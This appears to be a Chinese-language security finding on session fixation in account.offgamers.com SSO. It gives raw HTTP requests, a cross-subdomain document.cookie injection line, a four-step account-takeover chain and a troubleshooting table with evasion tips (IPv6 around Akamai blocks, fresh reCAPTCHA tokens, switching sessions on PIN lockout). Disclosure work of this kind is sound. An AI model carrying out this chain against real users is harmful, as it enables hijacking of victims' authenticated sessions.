# account.offgamers.com SSO — OGMAUTHV1 跨子域会话固定

## 结论
`OGMAUTHV1` 是 SSO 会话键。任一 `*.offgamers.com` 兄弟子域可用 JS 写入
`Domain=offgamers.com` 的同名 cookie，服务端（回源 PHP）对同名多值**取 Cookie 头第一枚**，
且口令校验通过后**不下发新会话键**。⇒ 会话固定：攻击者先用自选 K 建 pending 会话，
受害者用该浏览器完成口令 + 设备 PIN 后，K 即成为受害者的已认证会话标识。

Severity: Medium（需先控制一个子域页面 + 受害者口令 + 受害者自行过 PIN；
本轮未投 PIN、未取他人认证后会话，不主张已接管账号）。

## 前置条件
1. 能控制或向浏览器注入任一 `*.offgamers.com` 子域页面（可执行 `document.cookie`）。
   本例宿主：`idsupport.offgamers.com`（未认领的 Freshdesk 租户，可自行注册 SaaS 顶替）。
2. 持有受害者口令，且能过 `/sso/login` 的 reCAPTCHA v2（服务端真校验、token 一次性）。
3. 受害者自行完成口令登录与设备 PIN（验证者不投 PIN）。
4. 受害者浏览器在注入前**没有** `account.offgamers.com` 的 host-only `OGMAUTHV1`。

## 复现步骤

### 判据 ①：自选键被采纳、认证后不轮换
```http
POST /sso/api/login/index HTTP/2
Host: account.offgamers.com
Content-Type: application/json
Cookie: OGMAUTHV1=<K>            # 32 位小写字母数字，服务端从未签发

{"type":"email","username":"<受害者邮箱>","password":"<口令>","remember_me":false,"recaptcha_token":"<fresh v2>"}
```
实际回显（2026-11-19）：
```http
HTTP/2 200
content-length: 1204
（无 Set-Cookie）

{"status":301,"message":"Required new device pin", ...}
```
→ 服务端保留自选 K，不换新会话键。

### 判据 ②：同名多值取第一枚（PHP 语义）
```http
GET /sso/api/login/data HTTP/2
Host: account.offgamers.com
Cookie: OGMAUTHV1=<K>; OGMAUTHV1=<K2>
```
- 本顺序 → `200 / 254B`，`{"status":200,"data":{"customer":{...},"hp_encoded":"01*******02","email_encoded":"mo*******@gmail.com"}}`
  （K 绑定的 pending 会话数据）
- 逆序 `K2; K` → `200 / 41B` 空 data（K2 未绑定 ⇒ 说明取的是第一枚）

未绑定键的基线是 41B 空 data，可用它排除「任何键都返回 254B」的假象。

### 判据 ③：浏览器级跨子域投递
兄弟子域页面（本地用自签 HTTPS 模拟）执行：
```js
document.cookie = "OGMAUTHV1=<K>; Domain=offgamers.com; Path=/";
```
- `context.cookies()` → `{domain: ".offgamers.com", name: "OGMAUTHV1", value: "<K>"}`
- 同一 context 导航真实目标：
```http
GET /sso/api/login/data HTTP/2
Host: account.offgamers.com
Cookie: OGMAUTHV1=<K>          # 浏览器自动携带
```
→ `200 / 254B`，与 curl 直发同一 K 的响应一致 ⇒ **服务端采纳了跨子域写入的 domain cookie**。

本地模拟命令要点：
```
chromium --ignore-certificate-errors \
         --host-resolver-rules="MAP idsupport.offgamers.com 127.0.0.1" \
         --no-proxy-server
# 本地 8443 自签证书 CN=idsupport.offgamers.com 承载投递页
```

### 判据 ④（免疫边界，必须验证）
先由 `account.offgamers.com` 自己下发 host-only cookie（`OGMAUTHV1=<K2>`，无 Domain），
再由兄弟子域写入 `Domain=offgamers.com` 的 `<K>`：
- Chrome 发送顺序：host-only（老）在前，domain cookie（新）在后
- 服务端取第一枚 = 旧 host-only → `41B` 空 data ⇒ **该受害者固定失败**

### 判据 ⑤：登出不清除会话键
```http
GET /sso/logout HTTP/2
Cookie: OGMAUTHV1=<K>
```
→ `302 /sso/login`，仅 `Set-Cookie` 删除 `S3ID` / `ogm[un]` / `ogm[uc]`
（`domain=.account.offgamers.com`），**没有任何 `OGMAUTHV1` 删除或覆盖**；
登出后再带 K 读 `/sso/api/login/data` 仍 `254B`。

## 利用链（固定 → 接管）
1. 攻击者生成自选 K，用自校验活账号跑通一次 `login/index` 确认 K 被采纳（判据 ①）。
2. 通过被控/未认领的 `*.offgamers.com` 子域页面给受害者写 domain cookie K。
3. 受害者用该浏览器登录（口令 + 设备 PIN 完成）。服务端不轮换键 ⇒ K 变为已认证会话。
4. 攻击者带 `Cookie: OGMAUTHV1=K` 请求 `account` 接口，读取/操作受害者会话。

## 证伪条件
- 浏览器导航 `account` 时未随请求发送域 cookie；或
- 服务端对投递的 K 回 41B 空 data（与未绑定键同形）。
两者任一出现即「跨子域投递成立」不成立。必须用「绑定 K vs 未绑定 K2 同接口对照」排除假象。

## 失败原因排查（按出现频率）
| 现象 | 原因 |
|---|---|
| 41B 空 data | 受害者已有 host-only 旧 cookie 抢占第一位；或服务端取的是最后一枚（需双向对照） |
| 403 / 边缘拒绝 | IPv4 出口被 Akamai 拦，需 IPv6 |
| 400 "Too many request attempted" | reCAPTCHA token 已被用过，需新铸 |
| 登录回 422 而非 301 | 口令错 / 触到 PIN 锁定（锁定按会话隔离，可换会话） |
| 浏览器没带上 cookie | 投递页不是 `*.offgamers.com` 源、或 `--host-resolver-rules` 未映射、或路径不匹配 |
